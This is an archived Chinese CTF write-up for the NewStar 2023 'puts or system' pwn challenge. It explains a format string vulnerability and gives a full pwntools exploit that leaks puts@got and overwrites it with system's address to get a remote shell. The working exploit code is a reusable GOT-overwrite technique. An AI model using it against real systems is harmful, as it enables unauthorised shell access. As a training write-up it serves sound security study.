---
title: newstar2023 week3 - puts or system
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/12/W3_puts_or_system
published_at: '2023-10-12'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:0b596076a1cae694ca8d2fece6b2bbb91c5a46d274c344677713243595e64425
---

> **原文标题**：newstar2023 week3 - puts or system
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/12/W3_puts_or_system>
> **发布日期**：2023-10-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`putsorsys`, NX on, PIE off, Canary on, RELRO partial
ghidra分析为64位程序

## 解题思路

程序可多次输入，且存在格式化字符串漏洞；在printf后，执行了`puts("/bin/sh")`
根据题意，将puts调用替换为system调用就可以拿到shell

由于程序relro保护为partial，因此可以直接将`puts@got`地址改为system地址即可

%n系列写地址输出过的字符是**累计的**，所以计算失误就会导致攻击失败，
因此可以把小的数字放在前面，大的数字放在后面，方便计算

## EXPLOIT

```iseeu
from pwn import *
elf = ELF('putsorsys')
sh = remote('node4.buuoj.cn', 29595)
putsGot = elf.got['puts']

# payload 1
sh.sendline(b'1')
sh.sendlineafter(b'it', b'%9$sxxxx' + p64(putsGot)) # get puts@got

sh.recvuntil(b':\n')
putsGotAddr = u64(sh.recvline()[:6] + b'\0\0')
#addr = putsGotAddr - 0x179bf0 + 0x14f760
addr = putsGotAddr - 0x180ed0 + 0x150d60 # libc given, shift puts to system
print(hex(addr))

# payload 2
sh.sendline(b'1')
highAddr = (addr & 0xff0000) >> 16
sh.sendlineafter(b'it', f'%{highAddr}c%11$hhn%{(addr & 0xffff) - highAddr}c%12$hn'.ljust(24, '0').encode() + p64(putsGot + 2) + p64(putsGot))

sh.interactive()
```

## 第一次三血！

![](./images/01.webp)

Done.
